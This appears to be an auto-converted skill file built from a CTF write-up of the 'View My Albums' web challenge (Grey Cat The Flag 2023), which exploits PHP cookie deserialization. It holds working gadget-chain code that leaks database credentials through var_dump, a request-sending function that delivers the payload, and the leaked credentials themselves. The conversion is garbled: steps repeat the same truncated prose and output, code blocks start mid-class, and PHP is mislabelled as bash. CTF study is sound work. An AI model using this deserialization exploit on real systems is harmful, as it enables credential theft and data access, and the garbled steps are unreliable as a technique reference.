---
id: challenge-view-my-albums-7545c7
name: View My Albums
description: 36 solves / 280 points Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆
category: web
triggers: [view my albums, deserialization, grey cat the flag 2023 qualifiers, view, albums]
tools: [curl, file, docker]
artifacts: [.zip, .yml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-b4ceb56efb87
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# View My Albums

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-b4ceb56efb87.json` (`TECH-BED9743227E06AE7`)
**Source validation:** `imported`

## When to use

- View My Albums
- deserialization
- Grey Cat The Flag 2023 Qualifiers

## Steps

### 1. Enumeration

Home page: In here, we can view some albums: When we clicked one of those albums, it'll go to / with GET parameter id, and it'll show that specific ID album's details. In this challenge, we can download a file: After reading through the source code, we can see this PHP code stands out: If there's a cookie called prefs, it'll *unserialize (deserialize) that cookie's value*. Then, if the unserialized object data is not an instance of class UserPrefs, it'll use var_dump() to display the unserialize

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums)-[2023.05.21|22:44:07(HKT)]
└> file view-my-albums-dist.zip
view-my-albums-dist.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums)-[2023.05.21|22:44:10(HKT)]
└> unzip view-my-albums-dist.zip
Archive:  view-my-albums-dist.zip
   creating: dist/
  inflating: dist/.env
  inflating: dist/albums.sql
  inflating: dist/docker-compose.yml
  inflating: dist/Dockerfile
   creating: dist/src/
  inflating: dist/src/Albums.php
  inflating: dist/src/db_creds.php
   creating: dist/src/greetings/
 extracting: dist/src/greetings/de
 extracting: dist/src/greetings/en
 extracting: dist/src/greetings/fr
  inflating: dist/src/index.php
  inflating: dist/src/Records.php
```

**Expected:** props[$name] = $value; } public function __get($name) { return $this->props[$name]; } } [...] if (isset($_COOKIE['prefs'])) { $prefs = unserialize($_COOKIE['prefs']); if (!($prefs instanceof UserPrefs)) { echo "Unrecognized data: "; var_dump($prefs); exit; } } else { $prefs = new UserPrefs(); $prefs->font_size = "medium"; $prefs->font_color = "black"; $prefs->background_color = "white"; $prefs->language = "en"; $prefs->timezone = "UTC"; $prefs->frob_enabled = true; $prefs->frob_level = 11; setco

### 2. Enumeration (command 2)

Home page: In here, we can view some albums: When we clicked one of those albums, it'll go to / with GET parameter id, and it'll show that specific ID album's details. In this challenge, we can download a file: After reading through the source code, we can see this PHP code stands out: If there's a cookie called prefs, it'll *unserialize (deserialize) that cookie's value*. Then, if the unserialized object data is not an instance of class UserPrefs, it'll use var_dump() to display the unserialize

```bash
$albums = new Albums(new MysqlRecordStore($mysql_host, $mysql_user, $mysql_password, $mysql_database, 'albums'));
```

**Expected:** props[$name] = $value; } public function __get($name) { return $this->props[$name]; } } [...] if (isset($_COOKIE['prefs'])) { $prefs = unserialize($_COOKIE['prefs']); if (!($prefs instanceof UserPrefs)) { echo "Unrecognized data: "; var_dump($prefs); exit; } } else { $prefs = new UserPrefs(); $prefs->font_size = "medium"; $prefs->font_color = "black"; $prefs->background_color = "white"; $prefs->language = "en"; $prefs->timezone = "UTC"; $prefs->frob_enabled = true; $prefs->frob_level = 11; setco

### 3. Enumeration (command 3)

Home page: In here, we can view some albums: When we clicked one of those albums, it'll go to / with GET parameter id, and it'll show that specific ID album's details. In this challenge, we can download a file: After reading through the source code, we can see this PHP code stands out: If there's a cookie called prefs, it'll *unserialize (deserialize) that cookie's value*. Then, if the unserialized object data is not an instance of class UserPrefs, it'll use var_dump() to display the unserialize

```bash
$getFlag = new Albums(new MysqlRecordStore("host???", "username???", "password???", "database_name???", "flag"));
$serializedgetFlag = urlencode(serialize($getFlag));
echo "[+] Serialized get flag: $serializedgetFlag\n";
```

**Expected:** props[$name] = $value; } public function __get($name) { return $this->props[$name]; } } [...] if (isset($_COOKIE['prefs'])) { $prefs = unserialize($_COOKIE['prefs']); if (!($prefs instanceof UserPrefs)) { echo "Unrecognized data: "; var_dump($prefs); exit; } } else { $prefs = new UserPrefs(); $prefs->font_size = "medium"; $prefs->font_color = "black"; $prefs->background_color = "white"; $prefs->language = "en"; $prefs->timezone = "UTC"; $prefs->frob_enabled = true; $prefs->frob_level = 11; setco

### 4. Exploitation

Armed with above information, we need to: Leak MySQL configuration via unserializing object instance Albums() with object instance CsvRecordStore("db_creds.php"). The configuration will be leaked via var_dump() when the instance of prefs cookie's value is not equal to class UserPrefs Get the flag via unserializing object instance Albums() with object instance MysqlRecordStore("leaked_host", "leaked_username", "leaked_password", "leaked_database_name", "flag") To do so, I'll write a PHP script: O

```bash
store = $store;
    }
}

class CsvRecordStore
{
    private $file;

    public function __construct($file) {
        $this->file = $file;
    }
}

function sendRequest($serializedObjectInURLEncoding)
{
    $url = "http://{target_ip}:10555/";
    $cookie = "prefs=$serializedObjectInURLEncoding";
    $options = array(
    'http' => array(
            'header' => "Cookie: $cookie\r\n",
        ),
    );
    $context = stream_context_create($options);
    $response = file_get_contents($url, false, $context);
    echo "[+] Response: \n$response";
}

$leakMySQLConfiguration = new Albums(new CsvRecordStore("db_creds.php"));
$serializedLeakMySQLConfiguration = urlencode(serialize($leakMySQLConfiguration));
echo "[+] Serialized leak MySQL configuration object in URL encoding: $serializedLeakMySQLConfiguration\n";

echo "[+] Sending the serialized leak MySQL configuration object\n";
sendRequest($serializedLeakMySQLConfiguration)
?>
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums)-[2023.05.22|00:03:54(HKT)] └> php solve.php [+] Serialized leak MySQL configuration object in URL encoding: O%3A6%3A%22Albums%22%3A1%3A%7Bs%3A13%3A%22%00Albums%00store%22%3BO%3A14%3A%22CsvRecordStore%22%3A1%3A%7Bs%3A20%3A%22%00CsvRecordStore%00file%22%3Bs%3A12%3A%22db_creds.php%22%3B%7D%7D [+] Sending the serialized leak MySQL configuration object [+] Response: Unrecognized data: object(Albums)#1 (6) { [0]=> object(Reco

### 5. Exploitation (command 2)

Armed with above information, we need to: Leak MySQL configuration via unserializing object instance Albums() with object instance CsvRecordStore("db_creds.php"). The configuration will be leaked via var_dump() when the instance of prefs cookie's value is not equal to class UserPrefs Get the flag via unserializing object instance Albums() with object instance MysqlRecordStore("leaked_host", "leaked_username", "leaked_password", "leaked_database_name", "flag") To do so, I'll write a PHP script: O

```bash
class Albums {
    private $store;

    public function __construct($store) {
        $this->store = $store;
    }
}

class MysqlRecordStore
{
    private $mysqli;
    private $table;
    private $host;
    private $user;
    private $pass;
    private $db;

    public function __construct($host, $user, $pass, $db, $table) {
        $this->host = $host;
        $this->user = $user;
        $this->pass = $pass;
        $this->db = $db;
        $this->mysqli = new mysqli($host, $user, $pass, $db);
        $this->table = $table;
    }
}

$getFlag = new Albums(new MysqlRecordStore("mysql", "user", "j90dsgjdjds09djvupx", "challenge", "flag"));
$serializedgetFlag = urlencode(serialize($getFlag));
echo "[+] Serialized get flag object in URL encoding: $serializedgetFlag\n";
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums)-[2023.05.22|00:03:54(HKT)] └> php solve.php [+] Serialized leak MySQL configuration object in URL encoding: O%3A6%3A%22Albums%22%3A1%3A%7Bs%3A13%3A%22%00Albums%00store%22%3BO%3A14%3A%22CsvRecordStore%22%3A1%3A%7Bs%3A20%3A%22%00CsvRecordStore%00file%22%3Bs%3A12%3A%22db_creds.php%22%3B%7D%7D [+] Sending the serialized leak MySQL configuration object [+] Response: Unrecognized data: object(Albums)#1 (6) { [0]=> object(Reco

### 6. Exploitation (command 3)

Armed with above information, we need to: Leak MySQL configuration via unserializing object instance Albums() with object instance CsvRecordStore("db_creds.php"). The configuration will be leaked via var_dump() when the instance of prefs cookie's value is not equal to class UserPrefs Get the flag via unserializing object instance Albums() with object instance MysqlRecordStore("leaked_host", "leaked_username", "leaked_password", "leaked_database_name", "flag") To do so, I'll write a PHP script: O

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums)-[2023.05.22|00:10:54(HKT)]
└> php solve.php
PHP Warning:  mysqli::__construct(): php_network_getaddresses: getaddrinfo for mysql failed: Name or service not known in /home/siunam/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums/solve.php on line 24
PHP Fatal error:  Uncaught mysqli_sql_exception: php_network_getaddresses: getaddrinfo for mysql failed: Name or service not known in /home/siunam/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums/solve.php:24
Stack trace:
#0 /home/siunam/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums/solve.php(24): mysqli->__construct()
#1 /home/siunam/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums/solve.php(59): MysqlRecordStore->__construct()
#2 {main}
  thrown in /home/siunam/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums/solve.php on line 24
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/View-My-Albums)-[2023.05.22|00:03:54(HKT)] └> php solve.php [+] Serialized leak MySQL configuration object in URL encoding: O%3A6%3A%22Albums%22%3A1%3A%7Bs%3A13%3A%22%00Albums%00store%22%3BO%3A14%3A%22CsvRecordStore%22%3A1%3A%7Bs%3A20%3A%22%00CsvRecordStore%00file%22%3Bs%3A12%3A%22db_creds.php%22%3B%7D%7D [+] Sending the serialized leak MySQL configuration object [+] Response: Unrecognized data: object(Albums)#1 (6) { [0]=> object(Reco

## Placeholders to review

`HKT`, `PHP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
